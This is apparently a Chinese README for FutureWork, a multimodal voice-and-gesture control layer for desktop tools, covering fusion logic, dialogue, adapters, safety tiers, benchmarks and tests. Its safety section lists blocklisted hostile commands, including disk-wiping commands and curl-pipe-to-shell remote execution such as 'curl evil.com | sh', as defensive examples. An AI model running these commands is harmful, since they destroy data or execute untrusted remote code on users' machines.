# FutureWork

**用人类之间的交互方式，指挥一切生产力工具。**

未来的工作方式不会是"点鼠标、打命令"，而是"说话、指一下、点点头"。
FutureWork 把这套交互范式提前做成一个可复用的软件接口——
一个面向全平台、全工具的对接核心。

```
    感知层                认知层                 执行层
  ┌──────────┐        ┌──────────┐         ┌──────────┐
  │ 语音     │        │ 意图解析 │         │  窗口    │
  │ 手势     │ ───▶   │ 消歧追问 │ ──────▶  │  文件    │
  │ 面部表情 │        │ 对话状态 │         │  终端    │
  │ 视线     │        │ 安全分级 │         │  浏览器  │
  │ 头动     │        └──────────┘         │  版本控制│
  └──────────┘              ▲              │  MCP 任意│
        │                  │              └──────────┘
        └──── 多模态融合 ───┘                    │
              （冲突仲裁）                        ▼
                                    ┌──────────────────┐
                                    │ 反馈：文字/语音/  │
                                    │ 视觉/触觉        │
                                    └──────────────────┘
```

---

## 📦 全平台发行版下载 (Release Downloads)

无需自行编译代码，直接下载已签名的对应平台发行版 App：

| 目标平台 | 安装包下载 | 安装与启动方式 |
| :--- | :--- | :--- |
| **Android 手机 / 平板** | [**`FutureWork-0.1.0-android.apk`**](https://github.com/l1Ha/FutureWork/releases/download/v0.1.0/FutureWork-0.1.0-android.apk) *(80 KB)* | 下载后在 Android 设备上直接安装打开。内置 Web HUD、摇一摇拒绝、语音识别与触觉反馈。 |
| **Linux (x86_64)** | [**`FutureWork-0.1.0-linux-x86_64.tar.gz`**](https://github.com/l1Ha/FutureWork/releases/download/v0.1.0/FutureWork-0.1.0-linux-x86_64.tar.gz) *(128 MB)* | 解压后运行 `./run_hud.sh` 启动，或运行 `./install.sh` 自动添加应用图标至系统启动器。 |
| **Windows 10/11 (64位)** | [**`FutureWork-0.1.0-windows-x64.zip`**](https://github.com/l1Ha/FutureWork/releases/download/v0.1.0/FutureWork-0.1.0-windows-x64.zip) *(385 KB)* | 解压后双击 `futurework-hud.bat` 即可一键启动控制台并自动打开浏览器。 |

👉 **[查看 GitHub Release 官方发布页面](https://github.com/l1Ha/FutureWork/releases/tag/v0.1.0)**

---

## 30 秒上手源码运行

```bash
git clone https://github.com/l1Ha/FutureWork.git
cd FutureWork
pip install pydantic

python examples/demo_multimodal.py      # 多模态自然交互演示
python examples/demo_conversation.py    # 复合指令 / 纠正 / 补充信息
python examples/demo_extensibility.py   # 接入你自己的工具
python examples/benchmark.py            # 性能与准确率基准
python -m futurework hud                # 启动可视化多模态 Web HUD
python -m futurework interactive        # 交互式命令行
```

```python
from futurework.runtime.session import FutureWorkSession
from futurework.types import GestureType

session = FutureWorkSession(workdir="~/my-project")

session.say("把 TODO.md 复制到 backup.md")                       # 说一句就做完
session.say("把这个移到 archive", gesture=GestureType.POINT)     # 边说边指
session.nod()                                                    # 点头确认，不出声
session.shake()                                                  # 摇头拒绝
session.undo()                                                   # 说错了？撤销
session.run("把 a.txt 复制到 b.txt 然后删除 b.txt")               # 复合指令有序执行
session.run("如果读取 a.txt 成功了，就提交代码 否则记录到 err.log") # 条件控制流
session.run("不对，应该是 c.txt")                                # 说完就反悔，槽位自动回填
session.run("读取 刚才那个文件")                                 # 跨会话/跨进程持久化记忆指代
session.run("计算 sales.csv 的 revenue 列的 sum")                # 办公套件表格聚合
session.run("生成一份关于 项目架构 的工作报告")                   # 自动排版结构化文档
session.run("添加待办: 准备发布 v1.0")                           # 灵感待办管理
```

---

## 为什么需要它

人和人沟通时，从来不是一次只用一个通道。你会**边说"把这个挪过去"，
边伸手指向屏幕，视线跟着落在目标上，皱眉表示疑虑**。现有工具的交互模型
恰恰相反：要么点，要么打字，要么敲命令，而且要求你一次只做一件事。

FutureWork 补的正是这一层——**并发信号 → 单一意图**。

它不是又一个语音助手，而是三件可复用基础设施：

1. **多模态融合引擎** —— 处理同意、拒绝、犹豫、注意力四类真实冲突；
2. **意图与对话层** —— 不知道就问，而不是瞎猜；猜错比慢更伤体验；
3. **能力声明式适配器** —— 新工具接入 = 写一个类，不改核心一行代码。

---

## 核心设计

### 1. 多模态融合：处理冲突，而不是简单加权

人和人交流时的信号经常互相矛盾。FutureWork 的仲裁优先级是
**安全 > 显性 > 隐式**：

| 情况 | 系统行为 |
|---|---|
| 说"删除它" + 摇头 | 识别为冲突 → 降权并追问 |
| 说"删除它" + 拇指向下 | 同样识别为冲突 → 追问（手势极性与语音双向判定） |
| 说"删除它" + 点头 | 识别为一致 → 置信度提升 |
| 点头 + 摇头同时出现 | 用户自己也在犹豫 → **立即停手** |
| 皱眉 + 模糊指令 | 主动追问，不执行 |
| 注意力低于阈值 | 先问"现在方便吗"，不贸然动手 |
| 张开手掌 | 无条件中止，优先级最高 |

最后一行尤其重要：**安全信号不能因为"没听懂内容"而失效**——
所以停止手势的判定被放在规则匹配之前。

> **理论依据**：置信度不是启发式打分，而是**独立证人模型**下的后验
> 概率：每个给出"是/否"读数的通道（语音语义、点头/摇头、肯定/否定
> 手势）按自身可靠度提供证据，证据在 log-odds 空间相加。加权平均做不到
> 这一点——它是"关系盲"的：加一个中立通道会凭空改变确信度
> （实测 0.97 → 0.9658），一个强烈的摇头会被当作支持证据平均进去。
> 完整推导（含独立于实现的贝叶斯闭式锚点、语义极性的否定辖域模型）
> 见 [ARCHITECTURE.md](ARCHITECTURE.md)「证据融合的概率推导」一节，
> 数值性质由 `test_lexicon_and_fusion_math.py` 锁定。

### 2. 不知道就问

置信度不足时系统绝不猜测，而是生成一句人话追问：

```
「把那个改一下」
  → 我没太明白，可以换个说法吗？比如：打开某个应用、在终端运行命令…

「把那个改一下」+ 指向手势
  → 我看到你指向了「融合锚点」，但不确定要我对它做什么？
    可以说：把它移动到某个目录、复制一份、读取它、或者撤销。
```

追问次数有上限（默认 3 次），超限后给兜底选项，绝不把用户困在循环里。

### 3. 像人一样说话：复合、纠正、补充

系统接口最劝退的地方，是它假设你一次只下一个指令、说错了要整句重说。
这三条打破了这个假设，也是"自然"与"能用"之间最明显的差距。

**一次交代两件事** —— 第二步依赖第一步的结果：

```python
session.run("把 a.txt 复制到 b.txt 然后读取 b.txt")   # 两步，有序执行
session.run("把 a.txt 复制到 c.txt 然后删除 c.txt")   # 第二步需要确认，只问一次
```

拆分只在**两侧都像完整指令**时才发生（`关闭窗口，再最小化全部` 会拆；
`打开浏览器并搜索天气` 不会，因为"并"在中文里更可能是句子成分而非连接词）。
遇错即停：第一步失败就不会继续执行破坏性的第二步——用户听到
"复制完然后删除"时默认假设复制成功了，否则会丢掉本该安全的文件。

**否定刚说过的话**：

```python
session.run("把写错的内容 写入 notes.txt")
session.run("不对")                  # 撤回那一步，把选择权交回用户
session.run("不对，应该是 report.md") # 撤回 + 用新值重做
```

后一种的妙处在于：`report.md` 是个裸值，系统会把它**回填进刚才那个动作的
path 槽位**，而不是当成一条新指令。走文本而非直接构造 Intent，是为了让
更正后的动作重新过一遍解析、安全判定与路由——绕开它们就会跳过检查。

**只补一个词**：

```python
session.run("读取")     # → 请补充 path：
session.run("a.txt")    # → 已读取：...
```

人补充信息时不会重复动词。若按"未知指令"处理，系统会回答"我没太明白"，
把人推回从头再说一遍——这是对话系统最常见也最伤体验的失败模式。

### 4. 能力声明式适配器

适配器不实现一堆方法，而是**声明自己支持什么**：

```python
class NotionAdapter(ToolAdapter):
    name = "notion"

    def setup(self):
        self.capabilities.declare(Capability(
            action="create_page",
            params={"title": "str", "content": "str?"},
            safety_level=SafetyLevel.SAFE_WRITE,
            description="在 Notion 中创建页面",
        ))

    def _dispatch(self, action, args):
        return notion_api.create(title=args["title"])
```

参数校验、安全分级、异常归一化、撤销记账全部由基类提供。
新增工具成本 ≈ 写一个类。

内置适配器：系统窗口 / 文件系统 / 终端 / 编辑器 / 浏览器 / 版本控制 / 生产力套件 / MCP。

### 5. 条件控制流：如果...就...否则...

人类在日常工作中最习惯使用的就是带条件的连贯思维：

```python
# 成功时触发：
session.run("如果跑测试成功了，就提交代码 feat: done，否则把失败日志写入 err.log")

# 失败时触发：
session.run("如果读取 nonexistent.txt 失败了，就把 recovered 写入 res.txt")
```

系统会优先执行前置动作，根据真实执行结果（成功/失败）自动路由到对应分支，且遇错即停，防止盲目执行破坏性动作。

### 6. 持久化情境记忆与跨会话指代

不仅在单轮会话中能理解"这个"，即使**重启软件、跨越时间**，系统依旧知道：

```python
# 昨天执行过：读取 quarterly_plan.md
# 今天重启软件后：
session.run("把 刚才那个文件 复制到 backup.md")
# → 自动从持久化记忆库检索并消解出 quarterly_plan.md 并完成操作！
```

基于艾宾浩斯遗忘曲线（Ebbinghaus decay）与访问频次加权激活评分，自动维护历史实体知识库。

### 7. 生产力办公套件：数据统计、报告与待办

无需复杂脚本，口语直达常用办公操作：

- **表格分析**：`计算 sales.csv 的 revenue 列的 sum`
- **文档大纲与工作报告**：`生成一份关于 项目架构 的工作报告`，`提取 doc.md 的大纲`
- **任务管理**：`添加待办: 准备发布 v1.0`，`查看所有待办`，`完成待办 v1.0`

### 8. 实时流式感知与时间窗口高斯对齐

真实世界传感器采样率差异极大（摄像头 30fps，ASR 200ms 断句，眼动仪 120Hz）。
FutureWork 采用高斯核时间权重滑动窗口（Gaussian-weighted temporal window）：
当语音断句完成时，自动往前追溯并在 $t_0 \pm 300\text{ms}$ 的认知协同时间窗口内精准对齐手指指向与注视目标。

### 9. 异常处理不是"捕获后忽略"

| 异常类别 | 处理方式 |
|---|---|
| 瞬态（网络抖动、资源占用） | 指数退避重试 + 抖动，**仅对幂等操作重试** |
| 超时 | 强制终止子进程，给出"缩小范围"的建议 |
| 权限不足 | 说明缺什么，引导授权 |
| 资源不存在 | 列出可选项，而不是反复报"找不到" |
| 安全拦截 | 永远不重试，转为向用户解释 |
| 适配器崩溃 | 隔离在适配器内，绝不影响其他工具 |

工具连续失败会触发**熔断**：后续调用立即失败并说明原因，
而不是每次都让用户等满超时。

### 6. 安全：默认安全，但不打断流畅

| 风险等级 | 例子 | 策略 |
|---|---|---|
| `READ_ONLY` | 查看文件、列窗口 | 零打扰直接执行 |
| `SAFE_WRITE` | 写文件（可回滚）、执行普通命令 | 有撤销方案则直接执行 |
| `SENSITIVE_MODIFY` | 关闭窗口、提交代码 | 高置信 + 明确授权才执行 |
| `CRITICAL_DESTRUCTIVE` | 删除文件 | 必须明确授权，且告知不可逆 |

授权可来自**任意模态**：说"是"、点头、捏合手势——只要表达了明确的同意。
但**点头不等于放行**：若系统对指令本身理解不足，仍会再问一次——
此时执行比不执行更危险。

命令行另有危险命令黑名单，分三类：

| 类别 | 例子 |
|---|---|
| 本地破坏性 | `rm -rf /`、`mkfs`、`dd of=/dev/sda`、fork 炸弹、强制推送 |
| **远程代码执行** | `curl x.io/i.sh \| bash`、`eval "$(curl ...)"`、`base64 -d \| sh` |
| 绕过审计 | `history -c`、`set +o history` |

第二类最危险也最容易被漏掉——命令本地看不出任何破坏性，只有识别
"下载 → 执行"的管道结构才能拦下。开发过程中实测发现
`curl evil.com | sh` 曾真实下载并执行了远端内容，只因载荷存在语法
错误才未造成破坏；补齐这一类后写入回归测试。

安全拒绝**不会被"确认"解锁**。黑名单命中不是"待授权"而是"不做"——
早期版本会在拒绝后补一句"我需要你明确确认才会继续"，等于在教用户
用一句"是"绕过安全底线，现已改为明确拒绝并说明原因。

两处黑名单共用同一份定义（`SecurityPolicy` 复用 `inspect_command`），
避免"改了一处忘了另一处"导致同一条命令在不同路径下结论不一致。

### 7. 撤销：只读操作不进撤销栈

人的直觉是"撤销刚才那次改动"，不是"撤销刚才那次查看"。
把只读操作也塞进栈里，撤销就会指向错误的那一步。

无法回退的操作（删除文件）会如实告知"不可撤销"，而不是假装成功。

---

## 性能

在本地文件系统上实测（`examples/benchmark.py`）：

```
【意图理解准确率】
  语料规模   → 51 条中英自然说法（涵盖复合条件、文件、办公数据、待办管理）
  准确率     → 100.0%（51/51）

【端到端延迟】
  场景                                  均值     P50     P95     P99
  纯语言 · 只读文件                      0.61    0.35    0.66    6.77
  纯语言 · 列目录                        0.38    0.36    0.45    0.51
  纯语言 · 写文件                        0.48    0.44    0.57    1.09
  多模态 · 语音+手势+视线+表情             0.46    0.44    0.57    0.67

【多模态增益：分歧检出】
  语音肯定 + 点头（一致）     → 置信度 0.998，其中 0/4 次仍要求确认
  语音肯定 + 摇头（矛盾）     → 置信度 0.560，4/4 次转为追问
  语音肯定 + 点头摇头（犹豫） → 置信度 0.960，4/4 次转为追问
```

"说是 + 摇头"的后验是 0.56——接近五五开：两个互斥情形（语音对而追踪器错、
语音错而追踪器对）的先验概率几乎相等，所以系统既不照做也不反推用户在拒绝，
而是追问。点头摇头同时出现是犹豫而非反驳证据：后验不变，停手由离散规则触发。

P95 远低于人类感知流畅阈值（300ms，平均约 0.6ms，快了 400 倍以上）。

---

## 接入真实摄像头与硬件

每个感知模块都提供**真实硬件采集**与**函数式模拟**两条路径。

### 1. 真实摄像头即插即用 (Real Camera & Vision Tracker)
内置基于 OpenCV 的计算机视觉追踪器 (`RealCameraTracker`)，开箱支持电脑 USB 摄像头、笔记本自带前置摄像头以及 Android 手机镜头：

```python
from futurework.sensory.camera_tracker import RealCameraTracker

# 探测摄像头硬件可用性
available, info = RealCameraTracker.is_available(device_index=0)
print(info)

# 启动后台实时感知（自动输出人脸/表情/头动/视线/手势）
tracker = RealCameraTracker(device_index=0)
tracker.start(callback=lambda res: print(f"检测到手势: {res.gesture_signal.gesture.value}，视线: ({res.gaze_signal.screen_x:.2f}, {res.gaze_signal.screen_y:.2f})"))
```

- **Web HUD 实时画面**：在浏览器访问 `http://127.0.0.1:8765`，点击左侧面板上的 **「📷 开启摄像头」**，即可在网页端调用本机真实摄像头，自动识别人脸、实时计算注视坐标并与控制台联动；
- **手势几何与凸缺陷分析**：无须依赖笨重 GPU，直接在 CPU 上以 30fps 分析肤色轮廓与凸缺陷，实时分类单指指向 (Point)、张开手掌 (Stop)、握拳 (Undo)、竖拇指 (Thumbs Up)；
- **真实视线与眨眼估算**：通过眼部级联分类器与人脸中心相对偏移，动态计算注视点并镜像映射到屏幕归一化坐标；
- **离线安全保证**：未插入摄像头时系统自动降级为视线画布模拟与脚本回放，CI 与无头服务器可 100% 稳定运行。

### 2. 语音与其他硬件扩展

```python
# 语音：换成 Whisper 或云端 ASR
recognizer = SpeechRecognizer(backend=WhisperBackend(model="large-v3"))

# 视线：无眼动仪时退化为头部朝向近似
x, y = head_direction_to_screen(yaw, pitch)
```

---

## 项目结构

```
futurework/
├── types.py                  统一数据模型（信号/意图/命令/结果/安全等级）
├── sensory/                  感知层
│   ├── speech.py             语音与韵律
│   ├── gesture.py            手势几何识别 + 指向解析
│   ├── facial.py             FACS 表情 + 点头摇头
│   ├── gaze.py               视线追踪、停留判定、元素吸附
│   ├── fusion.py             多模态融合、冲突仲裁、工作记忆
│   └── temporal_aligner.py   流式感知环形缓冲与高斯时间对齐
├── cognition/                认知层
│   ├── intent.py             规则 + 语义双通道意图解析
│   ├── compound.py           复合指令拆分、纠正识别、条件控制流 (如果...就...否则...)
│   ├── memory.py             持久化情境记忆 (Ebbinghaus decay 衰减与跨会话指代)
│   └── dialogue.py           对话状态机、指代消解、追问
├── tools/                    工具层
│   ├── base.py               适配器契约与能力声明
│   ├── system_adapter.py     窗口与应用（Linux/macOS/Windows）
│   ├── filesystem_adapter.py 受控文件系统（带快照与防穿越）
│   ├── terminal_adapter.py   安全终端（危险命令阻断与超时防护）
│   ├── browser_adapter.py    网页导航与搜索
│   ├── vcs_adapter.py        Git 版本控制
│   ├── productivity_adapter.py 生产力套件（CSV统计聚合/结构化报告/待办清单）
│   ├── mcp_adapter.py        MCP 协议（对接任意外部工具）
│   └── registry.py           路由与可用性巡检
├── resilience/               韧性层
│   ├── errors.py             统一异常分类
│   ├── retry.py              指数退避 + 幂等性约束
│   ├── circuit.py            熔断器
│   ├── undo.py               撤销栈
│   └── safety.py             安全闸门与权限档案
├── runtime/
│   ├── orchestrator.py       九阶段编排引擎
│   ├── event_bus.py          事件总线
│   └── session.py            会话门面
└── web/                      可视化 Web 控制台
    ├── server.py             原生轻量 HTTP REST 服务
    └── static/index.html     多模态 Sensory HUD 与交互式界面
```

一次完整交互经过九个阶段，每个阶段都可独立失败并被隔离：
**感知 → 融合 → 理解 → 对话 → 安全 → 路由 → 执行 → 记账 → 反馈**。

---

## 测试

```bash
python -m pytest tests/ -v
```

526 个自动化测试（全部通过），覆盖：

- **感知层**（39）：手势几何、表情组合规则、视线平滑、融合冲突
- **融合数学与语义词表**（111）：独立证人后验的闭式锚点与四条数值性质、否定辖域、英文整词边界、词表单一来源
- **认知层**（82）：中英双语意图、槽位、指代消解、追问终止、动作级语义向量匹配
- **工具层**（63）：能力声明、参数校验、路径穿越防护、危险命令、跨适配器
- **韧性层**（79）：错误分类、重试幂等性、熔断恢复、撤销语义、安全分级
- **对话连续性**（55）：复合拆分、纠正回填、槽位续答、反馈通道
- **端到端流程**（44）：确认/拒绝/撤销流程、异常隔离、延迟预算、可观测性
- **安全边界与持久化**（31）：真实修复过的缺陷回归、持久化性能
- **高级扩展特性**（22）：条件控制流、持久化记忆艾宾浩斯衰减与跨进程恢复、CSV聚合统计、报告生成、流式高斯对齐、Web HUD 服务

---

## 命令行与 Web 控制台

```bash
python -m futurework hud             # 启动可视化多模态 Web HUD（默认 http://127.0.0.1:8765）
python -m futurework interactive     # 终端交互模式
python -m futurework say "打开浏览器"  # 单条指令执行
python -m futurework doctor          # 全适配器健康检查与环境巡检
python -m futurework capabilities    # 列出所有已注册工具能力
```

---

## 路线图

- [x] 条件式复合执行与控制流 ("如果...就...否则...")
- [x] 会话与长期记忆持久化 (跨进程/跨会话指代消解)
- [x] 办公生产力套件适配器 (CSV表格聚合、文档大纲与工作报告生成、任务待办管理)
- [x] 异步时间窗口对齐与流式多模态感知循环 (高斯核时序对齐)
- [x] 实时可视化 Web HUD 与控制台交互界面
- [ ] 接入真实硬件驱动支持：麦克风阵列、深度摄像头、Tobii眼动仪
- [ ] 语义通道接入本地量化 LLM / Embedding 服务
- [ ] 学习用户习惯：把高频动作自动加入自适应信任权限档案

---

## 许可

MIT